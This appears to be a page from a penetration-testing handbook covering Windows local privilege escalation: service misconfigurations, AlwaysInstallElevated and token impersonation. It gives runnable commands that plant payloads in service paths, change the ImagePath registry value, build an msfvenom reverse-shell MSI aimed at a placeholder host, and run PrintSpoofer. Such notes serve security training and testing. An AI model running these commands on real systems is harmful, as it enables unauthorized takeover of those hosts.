# # 🪜 PrivEsc (Local)
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR] Mission Control
> You have a foothold as a low-privileged user. Now escalate to SYSTEM or Administrator **on the local box** before moving laterally. The path depends on what's misconfigured: services, registry, tokens, or kernel patches.

---

> [!CHECK] **Enumeration Tools**
> - [ ] Run automated enumeration to identify local privilege escalation vectors.
> 
> > [!SUCCESS] Pro Tip
> > Run these **early** after initial access. They often reveal the fastest path to SYSTEM without manual digging.
> 
> > [!EXAMPLE] PowerShell (Windows)
> > ```powershell
> > Invoke-AllChecks                             # PowerUp: Run all local privilege escalation checks (services, registry, credentials)
> > Seatbelt.exe -group=all -full                # Seatbelt: Comprehensive host enumeration for security products, configs, and secrets
> > ```
> 
> > [!EXAMPLE] Bash (Linux / WES-NG)
> > ```bash
> > wes.py systeminfo.txt                        # WES-NG: Parse systeminfo output to identify missing kernel patches with known exploits
> > ```

---

> [!CHECK] **Service Misconfigurations**
> - [ ] Identify and exploit misconfigured Windows services running as SYSTEM.
> 
> > [!ATTENTION] Three Common Vectors
> > 1. **Unquoted Service Paths**: If a service path is `C:\Program Files\My App\service.exe` (no quotes), Windows tries `C:\Program.exe` first. Drop a malicious binary there.
> > 2. **Writable Service Binaries**: Current user can overwrite the service executable.
> > 3. **Writable Service Registry**: Current user can modify the `ImagePath` registry key to point to a malicious binary.
> 
> > [!EXAMPLE] CMD (Detection)
> > ```cmd
> > :: Unquoted Service Paths: Find services with unquoted paths (excluding C:\Windows)
> > wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """
> > 
> > :: Writable Service Binaries: Check if current user can modify the service executable
> > icacls "C:\Program Files\Vulnerable\service.exe"
> > 
> > :: Writable Service Registry: Check if current user can modify the ImagePath (requires Sysinternals accesschk)
> > accesschk.exe -uvwqk HKLM\SYSTEM\CurrentControlSet\Services\VulnerableSvc
> > ```
> 
> > [!EXAMPLE] Exploitation (After Identifying a Vulnerable Service)
> > ```cmd
> > :: For Unquoted Paths: Drop malicious binary at "C:\Program.exe"
> > copy /Y payload.exe "C:\Program.exe"
> > sc stop VulnerableSvc
> > sc start VulnerableSvc
> > 
> > :: For Writable Binaries: Overwrite the service executable
> > copy /Y payload.exe "C:\Program Files\Vulnerable\service.exe"
> > sc stop VulnerableSvc
> > sc start VulnerableSvc
> > 
> > :: For Writable Registry: Modify ImagePath to point to malicious binary
> > reg add HKLM\SYSTEM\CurrentControlSet\Services\VulnerableSvc /v ImagePath /t REG_EXPAND_SZ /d "C:\temp\payload.exe" /f
> > sc stop VulnerableSvc
> > sc start VulnerableSvc
> > ```

---

> [!CHECK] **AlwaysInstallElevated**
> - [ ] Exploit misconfigured MSI installer policies to install malicious packages as SYSTEM.
> 
> > [!DANGER] Critical Prerequisite
> > **Both** registry keys must be set to `0x1`:
> > - `HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated`
> > - `HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated`
> > 
> > If only one is set, the exploit **will not work**.
> 
> > [!EXAMPLE] CMD (Detection)
> > ```cmd
> > reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
> > reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
> > ```
> 
> > [!EXAMPLE] Exploitation
> > ```bash
> > # Generate a malicious MSI payload
> > msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=PORT -f msi -o payload.msi
> > 
> > # Install the MSI quietly (runs as SYSTEM due to AlwaysInstallElevated)
> > msiexec /quiet /qn /i C:\temp\payload.msi
> > ```

---

> [!CHECK] **Token Impersonation**
> - [ ] Abuse `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege` to spawn a SYSTEM shell.
> 
> > [!DANGER] Common in IIS / AppPool Accounts
> > Service accounts (especially IIS AppPool identities) frequently have `SeImpersonatePrivilege` enabled by default. This is the #1 path to SYSTEM on web servers.
> 
> > [!EXAMPLE] PrintSpoofer (Modern & Reliable)
> > ```cmd
> > PrintSpoofer.exe -i -c "C:\temp\revshell.exe"  # Spawn an interactive SYSTEM cmd prompt via Print Spooler named pipe impersonation
> > ```
> 
> > [!EXAMPLE] Metasploit Incognito (Legacy)
> > ```powershell
> > use incognito
> > list_tokens -u                               # List available delegation tokens
> > impersonate_token "NT AUTHORITY\SYSTEM"      # Impersonate the SYSTEM token
> > ```

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

